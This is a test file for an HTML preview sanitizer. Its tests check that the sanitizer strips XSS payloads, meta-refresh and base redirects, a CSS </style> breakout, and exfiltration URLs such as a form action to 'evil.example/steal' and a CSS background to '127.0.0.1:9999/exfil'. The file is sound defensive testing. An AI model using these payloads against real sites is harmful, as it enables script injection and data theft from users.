import { describe, expect, it } from "vite-plus/test";
import {
  isHtmlPath,
  MAX_HTML_PREVIEW_LENGTH,
  prepareIsolatedHtml,
} from "../common/lib/htmlPreview";

const SAMPLE_PNG_DATA =
  "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+ip1sAAAAASUVORK5CYII=";
const SAMPLE_SVG_DATA =
  "data:image/svg+xml;base64," +
  btoa('<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"></svg>');

describe("isHtmlPath", () => {
  it("recognizes .html and .htm extensions case-insensitively", () => {
    expect(isHtmlPath("/home/agent/index.html")).toBe(true);
    expect(isHtmlPath("/home/agent/PAGE.HTM")).toBe(true);
    expect(isHtmlPath("/home/agent/readme.md")).toBe(false);
    expect(isHtmlPath("/home/agent/app.tsx")).toBe(false);
  });
});

describe("prepareIsolatedHtml", () => {
  it("strips dangerous tags, event handlers, form actions, and external links", () => {
    const { srcDoc } = prepareIsolatedHtml(
      [
        "<!doctype html><html><head>",
        '<meta http-equiv="refresh" content="0;url=https://evil.example">',
        '<link rel="stylesheet" href="https://evil.example/a.css">',
        '<base href="https://evil.example/">',
        '<script>window.parent.__pwned = true;</script>',
        "</head><body>",
        '<h1 onclick="alert(1)">Hello</h1>',
        '<iframe src="https://evil.example"></iframe>',
        '<object data="https://evil.example/x.swf"></object>',
        '<embed src="https://evil.example/x.swf">',
        '<svg><foreignObject><div>bad</div></foreignObject><use href="https://evil.example/s.svg#x"></use></svg>',
        '<form action="https://evil.example/steal"><button formaction="https://evil.example/s2">Send</button></form>',
        '<a href="https://evil.example/out" target="_blank">External</a>',
        '<a href="javascript:alert(1)">JS</a>',
        '<a href="#section">Anchor</a>',
        "</body></html>",
      ].join(""),
    );

    const parsed = new DOMParser().parseFromString(srcDoc, "text/html");
    expect(parsed.querySelector("script")).toBeNull();
    expect(parsed.querySelector("iframe")).toBeNull();
    expect(parsed.querySelector("object")).toBeNull();
    expect(parsed.querySelector("embed")).toBeNull();
    expect(parsed.querySelector("link")).toBeNull();
    expect(parsed.querySelector("base")).toBeNull();
    expect(parsed.querySelector('meta[http-equiv="refresh"]')).toBeNull();
    expect(parsed.querySelector("foreignObject")).toBeNull();
    expect(parsed.querySelector("use")).toBeNull();
    expect(parsed.querySelector("[onclick]")).toBeNull();
    expect(parsed.querySelector("form")?.hasAttribute("action")).toBe(false);
    expect(parsed.querySelector("button")?.hasAttribute("formaction")).toBe(false);

    const links = [...parsed.querySelectorAll("a")];
    expect(links[0].hasAttribute("href")).toBe(false);
    expect(links[0].hasAttribute("target")).toBe(false);
    expect(links[1].hasAttribute("href")).toBe(false);
    expect(links[2].getAttribute("href")).toBe("#section");
  });

  it("sanitizes CSS, hoists inline styles, and blocks external url() and </style> breakouts", () => {
    const { srcDoc } = prepareIsolatedHtml(
      [
        "<style>",
        '/* sneaky */ @import url("https://evil.example/a.css");',
        "body { background-image: url(https://evil.example/px.gif); }",
        `.ok { background-image: url("${SAMPLE_PNG_DATA}"); color: #b7460c; }`,
        ".breakout { content: '</style><script>alert(1)</script>'; }",
        ".legacy { width: expression(alert(1)); -moz-binding: url(x); behavior: url(y); }",
        "</style>",
        '<p style="color: green; background: url(http://127.0.0.1:9999/exfil)">Hi</p>',
      ].join("\n"),
    );

    const parsed = new DOMParser().parseFromString(srcDoc, "text/html");
    const styles = parsed.querySelectorAll("style");
    expect(styles).toHaveLength(1);
    const cssText = styles[0].textContent ?? "";
    expect(cssText).not.toContain("@import");
    expect(cssText).not.toContain("evil.example");
    expect(cssText).not.toContain("127.0.0.1:9999");
    expect(cssText).not.toContain("expression(");
    expect(cssText).not.toContain("-moz-binding");
    expect(cssText).not.toContain("behavior:");
    expect(cssText).not.toContain("</style>");
    expect(cssText).toContain(SAMPLE_PNG_DATA);
    expect(cssText).toContain("color: #b7460c");

    const paragraph = parsed.querySelector("p")!;
    expect(paragraph.hasAttribute("style")).toBe(false);
    expect(paragraph.className).toMatch(/^hp-s\d+$/);
    expect(cssText).toContain(`.${paragraph.className} { color: green; background: none }`);
    expect(parsed.querySelector("script")).toBeNull();
  });

  it("allows safe data and resolved local images while stripping external images", () => {
    const resolved = new Map<string, string | null>([["/home/agent/logo.svg", SAMPLE_SVG_DATA]]);
    const { srcDoc, imagePaths } = prepareIsolatedHtml(
      [
        `<img id="data" src="${SAMPLE_PNG_DATA}" alt="data">`,
        '<img id="local" src="./logo.svg" alt="local" srcset="https://evil.example/a.png 2x">',
        '<img id="remote" src="https://evil.example/track.png" alt="remote">',
        '<img id="proto" src="//evil.example/track.png" alt="proto">',
      ].join(""),
      { basePath: "/home/agent/index.html", resolvedImages: resolved },
    );

    expect(imagePaths).toEqual(["/home/agent/logo.svg"]);
    const parsed = new DOMParser().parseFromString(srcDoc, "text/html");
    expect(parsed.querySelector("#data")?.getAttribute("src")).toBe(SAMPLE_PNG_DATA);
    expect(parsed.querySelector("#local")?.getAttribute("src")).toBe(SAMPLE_SVG_DATA);
    expect(parsed.querySelector("#local")?.hasAttribute("srcset")).toBe(false);
    expect(parsed.querySelector("#remote")?.hasAttribute("src")).toBe(false);
    expect(parsed.querySelector("#proto")?.hasAttribute("src")).toBe(false);
  });

  it("emits a strict CSP meta tag and respects only valid Tauri style nonces", () => {
    const withNonce = prepareIsolatedHtml("<p>hi</p>", { styleNonce: "Abc123+/=_-9" });
    expect(withNonce.srcDoc).toContain("default-src 'none'");
    expect(withNonce.srcDoc).toContain("script-src 'none'");
    expect(withNonce.srcDoc).toContain("connect-src 'none'");
    expect(withNonce.srcDoc).toContain("frame-src 'none'");
    expect(withNonce.srcDoc).toContain("form-action 'none'");
    expect(withNonce.srcDoc).toContain("img-src data:");
    expect(withNonce.srcDoc).toContain("style-src 'nonce-Abc123+/=_-9'");
    expect(withNonce.srcDoc).toContain('<style nonce="Abc123+/=_-9">');

    const withPlaceholder = prepareIsolatedHtml("<p>hi</p>", {
      styleNonce: "__TAURI_STYLE_NONCE__",
    });
    expect(withPlaceholder.srcDoc).toContain("style-src 'unsafe-inline'");
    expect(withPlaceholder.srcDoc).not.toContain("__TAURI_STYLE_NONCE__");

    const withBadNonce = prepareIsolatedHtml("<p>hi</p>", { styleNonce: 'bad"><script>' });
    expect(withBadNonce.srcDoc).toContain("style-src 'unsafe-inline'");
    expect(withBadNonce.srcDoc).not.toContain("bad");
  });

  it("truncates documents longer than MAX_HTML_PREVIEW_LENGTH", () => {
    const huge = `<p>${"a".repeat(MAX_HTML_PREVIEW_LENGTH + 50)}</p>`;
    const result = prepareIsolatedHtml(huge);
    expect(result.truncated).toBe(true);
    expect(result.srcDoc.length).toBeLessThan(huge.length + 1000);
  });
});
